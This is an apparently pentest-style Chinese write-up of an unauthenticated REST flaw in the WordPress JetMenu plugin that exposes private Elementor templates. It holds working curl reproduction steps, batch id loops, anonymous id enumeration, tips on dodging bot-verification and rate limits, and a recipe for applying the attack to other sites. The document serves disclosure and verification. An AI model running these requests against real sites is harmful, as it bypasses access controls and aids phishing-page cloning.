# JetMenu `get-blocks-template-content`：私有 Elementor 模板的第二个未鉴权读入口

## 一、一句话结论

`GET /wp-json/jet-menu-api/v2/get-blocks-template-content` 与
`GET /wp-json/jet-menu-api/v2/get-elementor-template-content` 是**同一读原语的两个入口**：
匿名零凭据按 `id` 即回吐私有 `elementor_library` 模板的完整 Elementor 内容（同 id 两路由响应**逐字节相同**），
而同一对象经核心 REST `/wp-json/wp/v2/elementor_library/{id}` 明确 `401 rest_forbidden`。

修复盲区：**只封 `get-elementor-template-content` 完全无效**，另一条路由照样放行。

## 二、前置条件

1. 目标为 WordPress，且装了 JetMenu（`/wp-json/jet-menu-api/v2` 可达）。
2. **无需任何账号 / Cookie / nonce / Token**（匿名零凭据）。
3. curl UA 可直连；**高频请求会触发 LiteSpeed Bot Verification 或 TLS RST** → 必须串行、请求间留间隔（≥2s）。
   直连返回 `000 / 0B` 时先退避再打，不要当成「路由不存在」。
4. 需要一个 `elementor_library` 的 post id。id 集可匿名枚举（见 §5）。

## 三、复现步骤（真实请求 / 真实回显）

```bash
T=https://<target>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(--noproxy '*' -skS -m 30 -A "$UA")
```

### 步骤 0 —— 路由注册（确认两个入口并列存在）

```bash
curl "${C[@]}" "$T/wp-json/jet-menu-api/v2" -o routes.json -w '%{http_code} %{size_download}\n'
# 实测 200 / 1691B，routes 含 4 条：
#   /jet-menu-api/v2/get-blocks-template-content       GET  args{id, dev}
#   /jet-menu-api/v2/get-elementor-template-content    GET  args{id, dev}
#   /jet-menu-api/v2/plugin-settings                   POST args{}
#   /jet-menu-api/v2/get-menu-items                    GET  args{menu_id, dev, lang}
# 随机命名空间作阴性基线：
curl "${C[@]}" "$T/wp-json/gcf_none_<rand>/v1" -w '\n[%{http_code} %{size_download}]\n'
#   实测 404 / 114B {"code":"rest_no_route",...}
```

### 步骤 1 —— 阴性基线：核心 REST 对同一对象正确拒绝

```bash
curl "${C[@]}" "$T/wp-json/wp/v2/elementor_library/14506" -w '\n[%{http_code} %{size_download}]\n'
# 实测 401 / 98B
# {"code":"rest_forbidden","message":"Sorry, you are not allowed to do that.","data":{"status":401}}
```

### 步骤 2 —— 缺口本体：匿名读取私有模板（主判据）

```bash
curl "${C[@]}" "$T/wp-json/jet-menu-api/v2/get-blocks-template-content?id=14506" \
  -o t14506.json -w '%{http_code} %{size_download}\n'
# 实测 200 / 7151B
# {"content":"<style>.elementor-widget-container .eael-protected-content-message{...}</style>...",
#  "contentElements":[],"styles":[],"scripts":[],"afterScripts":[]}
```

批量（同批 7 个私有模板全部命中，串行 + 间隔）：

```bash
for id in 5082 4823 13244 14065 8290 13752 14506; do
  printf '%-7s ' "$id"
  curl "${C[@]}" "$T/wp-json/jet-menu-api/v2/get-blocks-template-content?id=$id" \
    -o "t$id.json" -w '%{http_code} %{size_download}\n'
  sleep 2
done
# 实测：37988 / 37819 / 21562 / 12084 / 5145 / 137832 / 7151 字节，全部 200
```

### 步骤 3 —— 同源性证明：两路由同 id 响应 md5 逐字节相同

```bash
for id in 24 14506 13752 19229; do
  a=$(curl "${C[@]}" "$T/wp-json/jet-menu-api/v2/get-blocks-template-content?id=$id" | md5sum | cut -d' ' -f1)
  sleep 2
  b=$(curl "${C[@]}" "$T/wp-json/jet-menu-api/v2/get-elementor-template-content?id=$id" | md5sum | cut -d' ' -f1)
  echo "$id blocks=$a elementor=$b"
  sleep 2
done
# 实测四组全等（24 / 14506 / 13752 / 19229）
```

### 步骤 4 —— `dev=true` 走渲染分支，返回完整前台 HTML（扩大可观测面）

```bash
curl "${C[@]}" "$T/wp-json/jet-menu-api/v2/get-blocks-template-content?id=24&dev=true" \
  -o t24_dev.html -w '%{http_code} %{size_download}\n'
head -c 300 t24_dev.html
# 实测 200 / 132148B
# <div data-elementor-type="section" data-elementor-id="6862" class="elementor elementor-6862"
#      data-elementor-post-type="elementor_library">…
# 含逐元素 data-id / data-element_type / data-widget_type / data-settings 与渲染后的 <img>/<h2>/<h3>/<p>
```

对照：同 id 默认（无 dev）= 内联 CSS + 结构串（id=24 为 150707B）；
`id=14506&dev=true` → 200 / 430B，只返回站方维护横幅文本
（"System Upgrade in Progress – Payments are temporarily disabled…"）；
`id=5082&dev=true` → 200 / 10404B（登录弹窗真实 HTML，含站内登录跳转路径）。
⇒ `dev=true` 走的是**渲染分支**，不是 JSON 回读，两者不可混判。

### 步骤 5 —— 模板 id 集本身可匿名枚举

```bash
curl "${C[@]}" "$T/wp-json/wp/v2/search?type=post&subtype=elementor_library&per_page=100" \
  -o lib.json -w '%{http_code} %{size_download}\n'
# 实测 200 / 22324B，47 条 id+title+slug
# （Payment Problem / Maintenance Mode / SIGNUP TEMP / SIGNIN TEMP / Ultimate Search Result 等）
```

### 步骤 6 —— 阴性对照：不是任意 post 通读

```bash
for id in 1 2 3 4 5 999999 8354 16074 20562; do
  printf '%-8s ' "$id"
  curl "${C[@]}" "$T/wp-json/jet-menu-api/v2/get-blocks-template-content?id=$id" \
    -o /dev/null -w '%{http_code} %{size_download}\n'
  sleep 2
done
# 实测全部 200 / 78B：{"content":"","contentElements":[],"styles":[],"scripts":[],"afterScripts":[]}
# （8354=商品变体页、16074=shopengine-template、20562=WooCommerce 订单，均空壳）
# 附件类 id=19968/19967/19954/19229 → 83~87B，content 仅等于 post 标题，无正文
```

## 四、判据表

| 观测 | 含义 |
|---|---|
| `/wp-json/jet-menu-api/v2` → 200 且 routes 含 `get-blocks-template-content` | 插件已装、路由已注册（args = id, dev） |
| `/wp-json/wp/v2/elementor_library/{id}` → `401 rest_forbidden` | 该对象**确实受权限保护**，建立阴性基线 |
| `get-blocks-template-content?id={id}` → 200 + 非空 `content` | 权限绕过成立 |
| 两路由同 id 响应 md5 相同 | 同一读原语的两个入口 ⇒ 只封一条无效 |
| `dev=true` → 完整渲染 HTML（体积激增） | 渲染分支，可观测面更大 |
| 非 Elementor 文档 id → 78B 空壳 | 影响面限定在 Elementor 模板，**不构成订单/PII 读取** |
| `?subtype=elementor_library&per_page=100` → 47 条 | id 集可匿名枚举，无需爆破 |

## 五、影响与边界（别夸大）

**已证实**
- 匿名零凭据读取私有 `elementor_library` 模板的完整 Elementor 内容（多 id 命中）；
- 两条路由为同一原语的两个入口，同 id 响应逐字节相同 ⇒ 修复必须同时封两条；
- `dev=true` 返回完整渲染 HTML（结构 + data-settings + 渲染结果）；
- 模板 id 集可经核心 `/wp/v2/search` 匿名枚举。

**未证实 / 边界**
- 内容不含订单 / 买家 PII / 卡号 / 密钥（沿用同类条目 grep 结论；`dev=true` 产物亦是界面 HTML）；
- 非 Elementor 文档一律空壳 ⇒ **不能**当作「任意 post 通读」或订单读取；
- 真实价值是：私有 UI 模板（维护模式、支付问题、登录/注册弹窗、货币模板）结构与渲染结果可被批量读取，
  降低后续钓鱼页仿制与模板注入类验证成本。

## 六、证伪条件

1. `/wp-json/wp/v2/elementor_library/{id}` 匿名返回 200 ⇒「核心拒绝而插件放行」的差分不成立。
2. 两路由同 id 响应 md5 不同 ⇒ 不是同原语，需分别定级。
3. `id=20562` / `8354` 返回非 78B 空壳 ⇒「只对 Elementor 文档生效」不成立。
4. `get-blocks-template-content` 返回 `401 rest_forbidden` 或 `rest_no_route` ⇒ 已修补。

## 七、失败时的常见原因

1. **高频直连** → LiteSpeed Bot Verification 页或 TLS RST（curl 回 `000 / 0B`）。串行 + ≥2s 间隔，必要时换出口。
2. **走本机代理** → 响应被改写/截断，体积对不上。用 `--noproxy '*'` 或 `requests(trust_env=False)`。
3. **`dev=true` 与默认混判** → 默认返回内联 CSS 结构串（体积更大），`dev=true` 才是渲染 HTML；
   两者体积/形态不同属正常，不是「命令失败」。
4. **拿非 Elementor 的 post id 打** → 78B 空壳。先从 `?subtype=elementor_library` 取真实模板 id。
5. **只测一条路由就下结论「已修复」** → 必须两条都测，md5 对比。

## 八、同类目标泛化用法

任何 WordPress + JetEngine/JetMenu 系站点：

1. `GET /wp-json/jet-menu-api/v2` 看路由表与 args；
2. 对每个 `*template*content` 路由做同 id 双打 + md5 对比；
3. 用 `/wp/v2/search?subtype=elementor_library` 拿 id 集；
4. 用 `/wp/v2/elementor_library/{id}` 的 401 作阴性基线；
5. `dev=true` 单独判一次（渲染分支）。